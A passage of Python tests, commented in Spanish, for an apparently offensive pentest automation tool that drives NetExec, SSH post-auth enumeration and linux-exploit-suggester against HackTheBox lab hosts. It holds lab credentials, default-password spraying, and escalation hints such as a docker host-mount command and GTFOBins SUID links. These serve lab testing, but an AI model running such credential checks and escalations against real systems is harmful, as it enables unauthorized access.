            return 0, "SMB         10.129.232.130  445    DC               [+] voleur.htb\\ryan.naylor:HollowOct31Nyt "
        return 1, ("SMB         10.129.232.130  445    DC               [-] voleur.htb\\ryan.naylor:HollowOct31Nyt "
                   "STATUS_NOT_SUPPORTED (The request is not supported.)")
    globals()["run_capture"] = _fake_rc_krb_ok
    try:
        _krbok_res = provided_creds_check("10.129.232.130", [{"port": 445, "name": "microsoft-ds"}],
                                           [("ryan.naylor", "HollowOct31Nyt")], domain="voleur.htb")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_ns, _real_rc_ns
        globals()["maybe_setup_krb5"] = _real_msk
    _krbok_fp = next(r for r in _krbok_res if r["proto"] == "reuse-smb")
    assert any(s == "alta" and "arreglado solo" in t and "SÍ es una credencial VÁLIDA por Kerberos" in t
               for s, t in _krbok_fp["findings"]), _krbok_fp["findings"]
    assert any("credencial aportada válida" in t for _s, t in _krbok_fp["findings"])
    assert any("nxc smb 10.129.232.130 -u ryan.naylor -p HollowOct31Nyt -k --shares" in n
               for n in _krbok_fp["next"]), _krbok_fp["next"]
    # _creds_enum corrió con use_krb=True → TODAS sus llamadas nxc (closure A()) llevan '-k',
    # no solo el login que ya lo llevaba.
    assert any(" -k" in s["cmd"] and "--shares" in s["cmd"] for s in _krbok_fp["steps"]), _krbok_fp["steps"]
    assert any(" -k" in s["cmd"] and "--pass-pol" in s["cmd"] for s in _krbok_fp["steps"]), _krbok_fp["steps"]
    # B12 (negativo): sin skew de por medio, ninguna nota debe mencionar una resincronización
    # (nunca se llegó a necesitar).
    assert not any("resincronización" in s["note"] for s in _krbok_fp["steps"]), _krbok_fp["steps"]
    # provided_creds_check: el MISMO STATUS_NOT_SUPPORTED, pero ahora el reintento automático por
    # Kerberos (krb5.conf SÍ se dejó listo, maybe_setup_krb5 monkeypatcheada a True) TAMBIÉN falla
    # con '-k' — operator-reported en vivo (HTB Voleur, «svc_winrm»): NTLM y Kerberos coinciden en
    # rechazarla, así que el hallazgo/next-step NO debe repetir el "prueba -k" genérico (ya se
    # probó y falló): debe decir que probablemente la credencial está mal, y NO debe reañadir
    # _nxc_kerberos_retry_cmd (sería sugerir repetir exactamente lo que ya se hizo).
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["maybe_setup_krb5"] = lambda res, ip, domain, dc_host=None: True
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (
        1, "SMB         10.129.232.130  445    DC               [-] voleur.htb\\svc_winrm:AFireInsidedeOzarctica980219afi "
        "STATUS_NOT_SUPPORTED (The request is not supported.)")
    try:
        _krbfail_res = provided_creds_check("10.129.232.130", [{"port": 445, "name": "microsoft-ds"}],
                                             [("svc_winrm", "AFireInsidedeOzarctica980219afi")], domain="voleur.htb")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_ns, _real_rc_ns
        globals()["maybe_setup_krb5"] = _real_msk
    _krbfail_fp = next(r for r in _krbfail_res if r["proto"] == "reuse-smb")
    assert any(s == "media" and "STATUS_NOT_SUPPORTED" in t and "TAMBIÉN la rechazó" in t
               and "probablemente incorrectos" in t for s, t in _krbfail_fp["findings"]), _krbfail_fp["findings"]
    assert not any("Restrict NTLM" in t for _s, t in _krbfail_fp["findings"]), _krbfail_fp["findings"]
    assert not any("-k" in n and "krb5.conf" in n for n in _krbfail_fp["next"]), _krbfail_fp["next"]
    # Clock skew (operator-reported en vivo, HTB Voleur, 2ª vez: «ryan.naylor» con password
    # CORRECTA): el 1er reintento con '-k' rechaza el ticket por KRB_AP_ERR_SKEW (reloj local
    # desincronizado), NO porque la credencial esté mal. _kerberos_fallback debe re-sincronizar
    # (_try_clock_sync) y reintentar UNA vez más — aquí el 2º intento SÍ autentica (ntpdate
    # arregló el reloj de verdad) y debe tratarse exactamente como el camino "arreglado solo"
    # normal (NO como skew sin resolver).
    _real_have_ns, _real_try_sync_ns = have, _try_clock_sync

    def _fake_rc_skew_then_ok(cmd, timeout=None, **kw):
        if "ntpdate" in cmd:
            return 0, "CLOCK: time stepped by 50.123456"
        if "-k" in cmd:
            if not _fake_rc_skew_then_ok.calls:
                _fake_rc_skew_then_ok.calls += 1
                return 1, ("SMB         10.129.232.130  445    DC               [-] voleur.htb\\ryan.naylor:HollowOct31Nyt "
                           "KRB_AP_ERR_SKEW (Clock skew too great)")
            return 0, "SMB         10.129.232.130  445    DC               [+] voleur.htb\\ryan.naylor:HollowOct31Nyt "
        return 1, ("SMB         10.129.232.130  445    DC               [-] voleur.htb\\ryan.naylor:HollowOct31Nyt "
                   "STATUS_NOT_SUPPORTED (The request is not supported.)")
    _fake_rc_skew_then_ok.calls = 0
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["maybe_setup_krb5"] = lambda res, ip, domain, dc_host=None: True
    globals()["have"] = lambda name: name == "ntpdate"
    globals()["run_capture"] = _fake_rc_skew_then_ok
    try:
        _krbskewok_res = provided_creds_check("10.129.232.130", [{"port": 445, "name": "microsoft-ds"}],
                                               [("ryan.naylor", "HollowOct31Nyt")], domain="voleur.htb")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_ns, _real_rc_ns
        globals()["maybe_setup_krb5"], globals()["have"] = _real_msk, _real_have_ns
    _krbskewok_fp = next(r for r in _krbskewok_res if r["proto"] == "reuse-smb")
    assert any(s == "alta" and "arreglado solo" in t and "SÍ es una credencial VÁLIDA por Kerberos" in t
               for s, t in _krbskewok_fp["findings"]), _krbskewok_fp["findings"]
    assert not any("NO CONCLUYENTE" in t for _s, t in _krbskewok_fp["findings"]), _krbskewok_fp["findings"]
    assert not any("probablemente incorrectos" in t for _s, t in _krbskewok_fp["findings"]), _krbskewok_fp["findings"]
    assert any("ntpdate" in s["cmd"] for s in _krbskewok_fp["steps"]), _krbskewok_fp["steps"]
    # B12: el paso del reintento '-k' debe decir que SÍ hubo resincronización (antes la nota solo
    # mencionaba "resincronizando el reloj si hace falta" cuando el 2º intento TAMBIÉN fallaba por
    # skew — aquí el 2º intento autentica bien, pero el reloj SÍ se resincronizó de camino, y la
    # nota vieja no lo decía nunca en ese caso).
    assert any("-k" in s["cmd"] and "resincronización del reloj" in s["note"]
               for s in _krbskewok_fp["steps"]), _krbskewok_fp["steps"]
    # Clock skew que PERSISTE incluso tras re-sincronizar (ntpdate no instalado/sin red NTP/sigue
    # desviándose): aquí NO se debe decir "probablemente incorrectos" (NTLM y Kerberos NO han
    # llegado a comprobar de verdad la credencial, el KDC rechaza el ticket antes de eso) — debe
    # salir un hallazgo 'media' distinto, "NO CONCLUYENTE", con un next-step manual de ntpdate.
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["maybe_setup_krb5"] = lambda res, ip, domain, dc_host=None: True
    globals()["have"] = lambda name: False   # ntpdate no instalado: _try_clock_sync no puede arreglarlo

    def _fake_rc_skew_persists(cmd, timeout=None, **kw):
        if "-k" in cmd:
            return 1, ("SMB         10.129.232.130  445    DC               [-] voleur.htb\\ryan.naylor:HollowOct31Nyt "
                       "KRB_AP_ERR_SKEW (Clock skew too great)")
        return 1, ("SMB         10.129.232.130  445    DC               [-] voleur.htb\\ryan.naylor:HollowOct31Nyt "
                   "STATUS_NOT_SUPPORTED (The request is not supported.)")
    globals()["run_capture"] = _fake_rc_skew_persists
    try:
        _krbskewbad_res = provided_creds_check("10.129.232.130", [{"port": 445, "name": "microsoft-ds"}],
                                                [("ryan.naylor", "HollowOct31Nyt")], domain="voleur.htb")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_ns, _real_rc_ns
        globals()["maybe_setup_krb5"], globals()["have"] = _real_msk, _real_have_ns
    _krbskewbad_fp = next(r for r in _krbskewbad_res if r["proto"] == "reuse-smb")
    assert any(s == "media" and "NO CONCLUYENTE" in t and "clock skew" in t.lower()
               for s, t in _krbskewbad_fp["findings"]), _krbskewbad_fp["findings"]
    assert not any("probablemente incorrectos" in t for _s, t in _krbskewbad_fp["findings"]), _krbskewbad_fp["findings"]
    # Regresión (mensaje engañoso #4 de la auditoría): "Kerberos también la rechazó →
    # credencial probablemente incorrecta" se aplicaba a CUALQUIER fallo de '-k' que no fuera
    # clock skew — incluido KDC_ERR_S_PRINCIPAL_UNKNOWN (SPN sin resolver, no credencial mala).
    # _krb_reject_verdict debe distinguirlo y decir "NO CONCLUYENTE", no "probablemente
    # incorrectos".
    def _fake_rc_s_principal_unknown(cmd, timeout=None, **kw):
        if "-k" in cmd:
            return 1, ("SMB         10.129.232.130  445    DC               [-] voleur.htb\\svc_winrm:AFireInsidedeOzarctica980219afi "
                       "KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)")
        return 1, ("SMB         10.129.232.130  445    DC               [-] voleur.htb\\svc_winrm:AFireInsidedeOzarctica980219afi "
                   "STATUS_NOT_SUPPORTED (The request is not supported.)")
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["maybe_setup_krb5"] = lambda res, ip, domain, dc_host=None: True
    globals()["run_capture"] = _fake_rc_s_principal_unknown
    try:
        _krbnoncred_res = provided_creds_check("10.129.232.130", [{"port": 445, "name": "microsoft-ds"}],
                                               [("svc_winrm", "AFireInsidedeOzarctica980219afi")], domain="voleur.htb")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_ns, _real_rc_ns
        globals()["maybe_setup_krb5"] = _real_msk
    _krbnoncred_fp = next(r for r in _krbnoncred_res if r["proto"] == "reuse-smb")
    assert any(s == "media" and "NO CONCLUYENTE" in t for s, t in _krbnoncred_fp["findings"]), _krbnoncred_fp["findings"]
    assert not any("probablemente incorrectos" in t for _s, t in _krbnoncred_fp["findings"]), _krbnoncred_fp["findings"]
    assert any("ntpdate" in n and "-k" in n for n in _krbskewbad_fp["next"]), _krbskewbad_fp["next"]
    assert _try_clock_sync is _real_try_sync_ns   # no se monkeypatcheó por error, solo have/run_capture
    # #46: _cc_nxc — una credencial REAL por defecto mapeada a guest se anota como guest-mapping
    # (media), NO como 'credencial por defecto válida', y no cuenta como hit.
    globals()["run_capture"] = lambda *a, **kw: (0, "SMB 10.0.0.1 445 WIN [+] WIN\\administrator:Password123 (Guest)")
    try:
        _cc_gm = _fp("smb", "SMB", [445])
        _cc_hit = _cc_nxc(_cc_gm, "FAKE_NXC", "smb", "10.0.0.1", [("administrator", "Password123", "administrator:Password123")])
    finally:
        globals()["run_capture"] = _real_rc_gm
    assert _cc_hit is None, _cc_hit
    assert any("guest-mapping" in t for _s, t in _cc_gm["findings"]), _cc_gm["findings"]
    assert not any("credencial por defecto válida" in t for _s, t in _cc_gm["findings"]), _cc_gm["findings"]
    # TEMA 6/Priority 1 (retroalimentación): _cc_nxc(pool=…) suelda al pool de reutilización
    # cualquier credencial por defecto REAL que entre (nunca una sesión anónima/null/guest-mapping).
    globals()["run_capture"] = lambda *a, **kw: (0, "SMB 10.0.0.1 445 WIN [+] WIN\\administrator:Password123")
    try:
        _cc_pool = []
        _cc_gm2 = _fp("smb", "SMB", [445])
        _cc_hit2 = _cc_nxc(_cc_gm2, "FAKE_NXC", "smb", "10.0.0.1",
                           [("administrator", "Password123", "administrator:Password123")], pool=_cc_pool)
    finally:
        globals()["run_capture"] = _real_rc_gm
    assert _cc_hit2 == ("administrator", "Password123", "administrator:Password123"), _cc_hit2
    assert _cc_pool == [{"user": "administrator", "secret": "Password123", "is_hash": False}], _cc_pool
    # anónima (null/guest, contraseña vacía): NO se suelda al pool — no sirve para reutilizar.
    globals()["run_capture"] = lambda *a, **kw: (0, "SMB 10.0.0.1 445 WIN [+] WIN\\: (Guest)")
    try:
        _cc_pool_anon = []
        _cc_nxc(_fp("smb", "SMB", [445]), "FAKE_NXC", "smb", "10.0.0.1", [("", "", "null session")], pool=_cc_pool_anon)
    finally:
        globals()["run_capture"] = _real_rc_gm
    assert _cc_pool_anon == [], _cc_pool_anon
    # Pwn3d! (admin) también se suelda al pool.
    globals()["run_capture"] = lambda *a, **kw: (0, "SMB 10.0.0.1 445 WIN [+] WIN\\Administrator:P@ssw0rd (Pwn3d!)")
    try:
        _cc_pool_pwn = []
        _cc_nxc(_fp("smb", "SMB", [445]), "FAKE_NXC", "smb", "10.0.0.1",
                [("Administrator", "P@ssw0rd", "Administrator:P@ssw0rd")], pool=_cc_pool_pwn)
    finally:
        globals()["run_capture"] = _real_rc_gm
    assert _cc_pool_pwn == [{"user": "Administrator", "secret": "P@ssw0rd", "is_hash": False}], _cc_pool_pwn
    # #17: nxc_auth — 'Administrator' mapeado a guest no se reporta como 'sesión válida vía
    # Administrator' (null/guest fallan en este fixture para forzar llegar a Administrator).
    def _fake_na_gm(cmd, timeout=None, **kw):
        u = cmd[cmd.index("-u") + 1]
        if u == "Administrator":
            return 0, "SMB 10.0.0.1 445 WIN [+] WIN\\Administrator: (Guest)"
        return 1, f"SMB 10.0.0.1 445 WIN [-] WIN\\{u or 'anon'}: STATUS_LOGON_FAILURE"
    globals()["run_capture"] = _fake_na_gm
    try:
        _na_gm = _fp("smb", "SMB", [445])
        _na = nxc_auth("FAKE_NXC", "smb", "10.0.0.1", _na_gm)
    finally:
        globals()["run_capture"] = _real_rc_gm
    assert _na is None, _na
    assert not any("sesión válida" in t and "Administrator" in t for _s, t in _na_gm["findings"]), _na_gm["findings"]

    # ── Puerto incorrecto / falta --port ────────────────────────────────────────────────────────
    # #3: _NXC_DEFAULT_PORT tiene smb/ldap → se emite '--port' cuando el real difiere del por
    # defecto (verificado contra nxc proto_args: smb default=445, ldap default=389). Antes dp=None
    # para smb y '--port' nunca salía → un SMB 139-only se confirmaba contra 445 y se perdía.
    assert _NXC_DEFAULT_PORT["smb"] == 445 and _NXC_DEFAULT_PORT["ldap"] == 389
    assert "wmi" not in _NXC_DEFAULT_PORT   # wmi es choices={135}: no se incluye
    _cs_cmd = {}
    def _fake_cs_rc(cmd, timeout=None, **kw):
        _cs_cmd["cmd"] = cmd
        return 0, "SMB 10.0.0.1 139 WIN [+] WIN\\u:p"
    globals()["run_capture"] = _fake_cs_rc
    try:
        _nxc_confirm_smb("FAKE_NXC", "10.0.0.1", "u", "p", 139, _NXC_DEFAULT_PORT["smb"], False)
    finally:
        globals()["run_capture"] = _real_rc_gm
    assert "--port" in _cs_cmd["cmd"] and "139" in _cs_cmd["cmd"], _cs_cmd["cmd"]

    # #48/#38: fp_vnc/cc_vnc detectan el token REAL de nxc 'No Auth:True' (antes buscaban
    # 'No Authentication'/'without password', que nxc NUNCA imprime → detección muerta) y pasan
    # '--port' por cada puerto (antes fp_vnc solo probaba 5900 → se perdía VNC en 5901-5906).
    _vnc_cmds, _real_nxc_bin_gm = [], nxc_bin
    def _fake_vnc_rc(cmd, timeout=None, **kw):
        _vnc_cmds.append(cmd)
        return 0, "VNC 10.0.0.1 5901 HOST RFB 003.008 (No Auth:True)"
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_vnc_rc
    try:
        _fv = fp_vnc("10.0.0.1", [{"port": 5901}], [{"port": 5901, "name": "vnc", "scripts": {}}], {}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_gm, _real_rc_gm
    assert any(s == "critica" and "5901" in t for s, t in _fv["findings"]), _fv["findings"]
    assert any("--port" in c and "5901" in c for c in _vnc_cmds), _vnc_cmds

    # #37: fp_redis pasa '-p <puerto>' (antes iba siempre a 6379 → Redis en otro puerto se perdía)
    # y marca 'critica' (alineado con cc_redis; antes 'alta' para el MISMO hecho).
    _real_have_r = globals()["have"]
    globals()["have"], globals()["run_capture"] = (lambda *_a, **_k: True), (lambda *a, **k: (0, "# Server\r\nredis_version:7.0.0"))
    try:
        _fr = fp_redis("10.0.0.1", [{"port": 6380}], [{"port": 6380, "name": "redis", "scripts": {}}], {}, False)
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_r, _real_rc_gm
    assert any(s == "critica" and "6380" in t for s, t in _fr["findings"]), _fr["findings"]

    # #50: FTP anónimo (contraseña 'anonymous@...', no vacía) se puntúa como acceso anónimo (media),
    # no como 'credencial por defecto válida' (alta) — coherente con null/guest de SMB/LDAP.
    globals()["run_capture"] = lambda *a, **kw: (0, "FTP 10.0.0.1 21 HOST [+] anonymous:anonymous@palantir")
    try:
        _ftp_an = _fp("ftp", "FTP", [21])
        _cc_nxc(_ftp_an, "FAKE_NXC", "ftp", "10.0.0.1", [("anonymous", "anonymous@palantir", "anónimo")])
    finally:
        globals()["run_capture"] = _real_rc_gm
    assert any(s == "media" and "anónimo" in t for s, t in _ftp_an["findings"]), _ftp_an["findings"]
    assert not any("credencial por defecto válida" in t for _s, t in _ftp_an["findings"]), _ftp_an["findings"]

    # TEMA 7 (NetExec): _cc_nxc(local_auth=True) — 'sa' en MSSQL es SIEMPRE una cuenta SQL nativa,
    # nunca de dominio (nxc/mssql.py: 'conn.login(..., not self.args.local_auth)', confirmado en el
    # código fuente real) — sin '--local-auth' nxc la autentica como Windows auth y ninguna
    # contraseña por defecto de 'sa' llegaba a probarse de verdad. Con local_auth=True debe salir
    # '--local-auth' y NUNCA '-d' (aunque se pase domain: ambos expresan lo mismo, auth local).
    _ccla_cmds = []
    def _fake_ccla(cmd, timeout=None, **kw):
        _ccla_cmds.append(cmd)
        return 0, "MSSQL 10.0.0.9 1433 SQL01 [+] SQL01\\sa:sa"
    globals()["run_capture"] = _fake_ccla
    try:
        _ccla_res = _fp("mssql", "MSSQL", [1433])
        _ccla_hit = _cc_nxc(_ccla_res, "FAKE_NXC", "mssql", "10.0.0.9", [("sa", "sa", "sa/sa")],
                           domain="INLANEFREIGHT", local_auth=True)
    finally:
        globals()["run_capture"] = _real_rc_gm
    assert _ccla_hit == ("sa", "sa", "sa/sa"), _ccla_hit
    assert "--local-auth" in _ccla_cmds[0], _ccla_cmds[0]
    assert "-d" not in _ccla_cmds[0], _ccla_cmds[0]
    # sin local_auth (comportamiento de siempre para el resto de protocolos): sigue sin '--local-auth'
    # y SÍ lleva '-d' si se pasa domain.
    _ccla_cmds2 = []
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_ccla_cmds2.append(cmd), (0, "SMB 10.0.0.1 445 WIN [-] no"))[1]
    try:
        _cc_nxc(_fp("smb", "SMB", [445]), "FAKE_NXC", "smb", "10.0.0.1",
               [("Administrator", "", "Administrator sin contraseña")], domain="WORKGROUP")
    finally:
        globals()["run_capture"] = _real_rc_gm
    assert "--local-auth" not in _ccla_cmds2[0] and "-d" in _ccla_cmds2[0], _ccla_cmds2[0]

    # cc_mssql (cableo completo): local_auth=True en el intento Y en el next-step sugerido, que
    # además debe llevar '--port' cuando la instancia no está en el 1433 por defecto (antes ambos
    # se ignoraban: ni el intento con 'sa' entraba nunca, ni el comando sugerido servía de verdad).
    _real_nxcbin_ccmq = nxc_bin
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    _ccmq_cmds = []
    def _fake_ccmssql(cmd, timeout=None, **kw):
        _ccmq_cmds.append(cmd)
        if cmd[1:3] == ["mssql", "10.0.0.9"] and "-u" in cmd and cmd[cmd.index("-u") + 1] == "sa" and cmd[cmd.index("-p") + 1] == "":
            return 0, "MSSQL 10.0.0.9 14330 SQL01 [+] SQL01\\sa: (Pwn3d!)"
        return 1, "MSSQL 10.0.0.9 14330 SQL01 [-] SQL01\\sa: STATUS_LOGON_FAILURE"
    globals()["run_capture"] = _fake_ccmssql
    try:
        _ccmq_res = cc_mssql("10.0.0.9", [{"port": 14330}], False, domain="INLANEFREIGHT")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_ccmq, _real_rc_gm
    assert any("--local-auth" in c and "--port" in c and "14330" in c for c in _ccmq_cmds), _ccmq_cmds
    assert any("--local-auth" in n and "--port 14330" in n for n in _ccmq_res["next"]), _ccmq_res["next"]
    assert any(s == "critica" and "administrador" in t.lower() for s, t in _ccmq_res["findings"]), _ccmq_res["findings"]

    # ── SSH: enumeración post-auth de solo lectura (sudo -l/SUID/SGID/capabilities/cron) ──────
    # Linux era donde palantir tenía menos peso: SMB/LDAP ya encadenaban --shares/--users/roasting
    # tras una credencial válida, pero SSH se quedaba SOLO con el login — ver _ssh_post_enum.
    assert _split_ssh_enum("__PALANTIR_ID__\nroot\n__PALANTIR_GROUPS__\nroot docker\n") == {
        "id": "root", "groups": "root docker"}
    assert _split_ssh_enum("") == {}
    assert _split_ssh_enum("sin marcadores, shell restringida") == {}
    # _parse_sudo_l: los 3 formatos reales de sudoers que importan (ALL sin contraseña, ALL CON
    # contraseña ya conocida, y binarios NOPASSWD concretos) + el caso sin ningún privilegio.
    assert _parse_sudo_l("User op may run the following commands:\n    (ALL) NOPASSWD: ALL") == (True, False, [])
    assert _parse_sudo_l("User op may run:\n    (ALL : ALL) ALL") == (False, True, [])
    assert _parse_sudo_l(
        "User op may run:\n    (root) NOPASSWD: /usr/bin/find, /usr/bin/vim /etc/hosts"
    ) == (False, False, ["find", "vim"])
    assert _parse_sudo_l("Sorry, user op may not run sudo on host.") == (False, False, [])
    assert _parse_sudo_l("") == (False, False, [])
    # _suid_interesting: la baseline de fábrica no es ruido (passwd/sudo/su…) pero un intérprete
    # con SUID SÍ es la señal real que esto existe para no perderse.
    assert _suid_interesting("/usr/bin/passwd\n/usr/bin/sudo\n/usr/bin/python3.8\n") == ["/usr/bin/python3.8"]
    assert _suid_interesting("/usr/bin/passwd\n/bin/su\n") == []
    assert _suid_interesting("") == []
    # _parse_caps: cap_setuid/cap_sys_admin+ep son la vía de escalada; cap_net_bind_service (p.
    # ej. para escuchar en <1024 sin root) es ruido habitual y NO debe generar un hallazgo.
    assert _parse_caps("/usr/bin/python3.8 = cap_setuid+ep\n") == [("/usr/bin/python3.8", "cap_setuid+ep")]   # formato antiguo (libcap <2.25)
    assert _parse_caps("/usr/bin/ping = cap_net_raw+ep\n") == []
    assert _parse_caps("") == []
    # BUG: formato MODERNO de getcap (libcap >=2.25, Ubuntu 20.04+/Debian 11+/Kali) 'path cap=ep' —
    # el split en '=' de antes metía la cap en el lado de la ruta y la perdía (falso negativo real).
    assert _parse_caps("/usr/bin/python3.8 cap_setuid=ep\n") == [("/usr/bin/python3.8", "cap_setuid=ep")]
    assert _parse_caps("/usr/sbin/getcap cap_net_admin,cap_sys_admin=ep\n") == [("/usr/sbin/getcap", "cap_net_admin,cap_sys_admin=ep")]
    assert _parse_caps("/usr/bin/ping cap_net_raw=ep\n") == []   # cap_net_raw sigue siendo ruido en ambos formatos
    assert _parse_caps("/opt/cap_setuid_helper cap_net_raw=ep\n") == []   # 'cap_setuid' SOLO en el nombre de la ruta → NO es FP
    # Integración de punta a punta: credencial SSH ya validada → _ssh_post_enum detecta grupo
    # docker (root-equivalente), sudo NOPASSWD: ALL y un SUID fuera de la baseline, todo en UNA
    # sola conexión (1 solo comando sshpass/ssh, nunca el módulo ssh de nxc — bug de paramiko).
    _ssh_cmds = []
    def _fake_ssh_rc(cmd, timeout=None, input_text=None, **kw):
        _ssh_cmds.append((cmd, input_text))
        out = ("__PALANTIR_ID__\nuid=1000(op)\n"
               "__PALANTIR_GROUPS__\nop sudo docker\n"
               "__PALANTIR_OS__\nUbuntu 22.04\nLinux dc04 5.15.0\n"
               "__PALANTIR_SUDO__\nUser op may run:\n    (ALL) NOPASSWD: ALL\n"
               "__PALANTIR_SUID__\n/usr/bin/passwd\n/usr/bin/python3.8\n"
               "__PALANTIR_SGID__\n\n__PALANTIR_CAPS__\n\n__PALANTIR_CRON__\n")
        return 0, out
    _real_have_ssh, _real_rc_ssh = globals()["have"], run_capture
    globals()["have"] = lambda name: name == "sshpass"
    globals()["run_capture"] = _fake_ssh_rc
    try:
        _ssh_res = _fp("reuse-ssh", "Credenciales aportadas — SSH", [22])
        _ssh_post_enum(_ssh_res, "10.0.0.1", 22, "op", "Summer2024!")
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_ssh, _real_rc_ssh
    assert len(_ssh_cmds) == 1, _ssh_cmds                              # UNA sola conexión, no una por chequeo
    _ssh_cmd0, _ssh_in0 = _ssh_cmds[0]
    assert _ssh_cmd0[0] == "sshpass" and "-f" in _ssh_cmd0, _ssh_cmd0
    assert "ssh" in _ssh_cmd0 and "op@10.0.0.1" in _ssh_cmd0 and "-p" in _ssh_cmd0 and "22" in _ssh_cmd0, _ssh_cmd0
    assert "Summer2024!" not in _ssh_cmd0, _ssh_cmd0                   # la contraseña NUNCA va por argv
    assert _ssh_in0 == "Summer2024!\n", _ssh_in0                       # … va por stdin (sudo -S la lee de ahí)
    assert any(s == "critica" and "docker" in t for s, t in _ssh_res["findings"]), _ssh_res["findings"]
    assert any(s == "critica" and "NOPASSWD: ALL" in t for s, t in _ssh_res["findings"]), _ssh_res["findings"]
    assert any(s == "alta" and "python3.8" in t for s, t in _ssh_res["findings"]), _ssh_res["findings"]
    assert any("docker run -v /:/mnt" in n for n in _ssh_res["next"]), _ssh_res["next"]
    assert any("gtfobins.github.io/gtfobins/python3.8/#suid" in n for n in _ssh_res["next"]), _ssh_res["next"]
    # La salida CRUDA del paso enmascara la contraseña (no aplica aquí, no aparece en la salida
    # remota) pero el paso SÍ se registra como OK (hubo secciones reconocibles).
    assert _ssh_res["steps"][0]["ok"] is True, _ssh_res["steps"][0]
    # sshpass ausente: no se intenta nada por red, se deja el comando manual + 'missing'.
    globals()["have"] = lambda name: False
    try:
        _ssh_nores = _fp("reuse-ssh", "Credenciales aportadas — SSH", [22])
        _ssh_post_enum(_ssh_nores, "10.0.0.1", 22, "op", "x")
    finally:
        globals()["have"] = _real_have_ssh
    assert "sshpass" in _ssh_nores["missing"], _ssh_nores["missing"]
    assert any("ssh op@10.0.0.1" in n for n in _ssh_nores["next"]), _ssh_nores["next"]
    # Shell restringida/rbash: ningún marcador reconocible → hallazgo 'info', no un falso "sin sudo".
    globals()["have"] = lambda name: name == "sshpass"
    globals()["run_capture"] = lambda cmd, timeout=None, input_text=None, **kw: (0, "rbash: comando no permitido")
    try:
        _ssh_rbash = _fp("reuse-ssh", "Credenciales aportadas — SSH", [22])
        _ssh_post_enum(_ssh_rbash, "10.0.0.1", 22, "op", "x")
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_ssh, _real_rc_ssh
    assert any(s == "info" and "shell restringida" in t for s, t in _ssh_rbash["findings"]), _ssh_rbash["findings"]

    # ── Linux: versión de kernel/sudo/polkit (dato que nmap NUNCA ve) → linux-exploit-suggester
    # EN LOCAL (nunca contra el objetivo) + el MISMO searchsploit offline de la Fase 5b ──────────
    assert _parse_os_versions(
        "PRETTY_NAME=\"Ubuntu 20.04\"\nVERSION_ID=\"20.04\"\n\nLinux dc04 5.4.0-96-generic #108 x86_64\n\n"
        "5.4.0-96-generic\n\nSudo version 1.8.31\n\npkexec version 0.105\n") == ("5.4.0-96-generic", "1.8.31", "0.105")
    assert _parse_os_versions("") == (None, None, None)
    assert _parse_os_versions("Sudo version 1.9.5p2\n") == (None, "1.9.5p2", None)
    # Vía dpkg (sin pkexec en PATH): 'Version: X' también cuenta.
    assert _parse_os_versions("Version: 0.105-26ubuntu1.3\n")[2] == "0.105-26ubuntu1.3"
    # _parse_les: formato REAL confirmado en el código fuente de linux-exploit-suggester.sh (el
    # bucle final que imprime cada entrada: '[+] [CVE-x] nombre' + '   Exposure: <nivel>').
    _les_sample = (
        "\n[+] [CVE-2022-0847] Dirty Pipe\n\n   Details: https://dirtypipe.cm4all.com/\n"
        "   Exposure: highly probable\n   Tags: ubuntu=20.04|21.04\n"
        "   Download URL: https://www.exploit-db.com/download/50808\n"
        "[+] [CVE-2009-1185] udev Netlink\n\n   Details: http://x\n"
        "   Exposure: less probable\n   Download URL: https://www.exploit-db.com/download/8572\n")
    _les_hits = _parse_les(_les_sample)
    assert _les_hits == [("CVE-2022-0847", "Dirty Pipe", "highly probable"),
                          ("CVE-2009-1185", "udev Netlink", "less probable")], _les_hits
    assert _parse_les("") == []
    assert _parse_les("sin coincidencias, kernel limpio") == []
    # _kernel_exploit_suggest: EN LOCAL (nunca toca la red/el objetivo) — se ejecuta 1 sola vez
    # con '-k <versión>' y el hallazgo 'highly probable' sale en 'critica'.
    _les_cmds = []
    def _fake_les_rc(cmd, timeout=None, **kw):
        _les_cmds.append(cmd)
        return 0, _les_sample
    _real_have_les, _real_rc_les = globals()["have"], run_capture
    globals()["have"] = lambda name: name in ("les.sh",)
    globals()["run_capture"] = _fake_les_rc
    try:
        _les_res = _fp("reuse-ssh", "x", [22])
        _kernel_exploit_suggest(_les_res, "5.4.0-96-generic")
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_les, _real_rc_les
    assert len(_les_cmds) == 1 and _les_cmds[0][-2:] == ["-k", "5.4.0-96-generic"], _les_cmds
    assert any(s == "critica" and "CVE-2022-0847" in t for s, t in _les_res["findings"]), _les_res["findings"]
    assert any("CVE-2009-1185" not in t for s, t in _les_res["findings"])   # 'less probable' no se lista arriba
    assert any("-f" in n for n in _les_res["next"]), _les_res["next"]
    # linux-exploit-suggester ausente: se deja constancia en 'missing', sin tocar la red.
    globals()["have"] = lambda name: False
    try:
        _les_nores = _fp("reuse-ssh", "x", [22])
        _kernel_exploit_suggest(_les_nores, "5.4.0")
    finally:
        globals()["have"] = _real_have_les
    assert "linux-exploit-suggester" in _les_nores["missing"], _les_nores["missing"]
    # Todo 'less probable': se anota como ruido histórico (info), no se oculta sin más.
    globals()["have"] = lambda name: name in ("les.sh",)
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0,
        "[+] [CVE-2009-1185] udev Netlink\n\n   Details: http://x\n   Exposure: less probable\n"
        "   Download URL: https://www.exploit-db.com/download/8572\n")
    try:
        _les_lp = _fp("reuse-ssh", "x", [22])
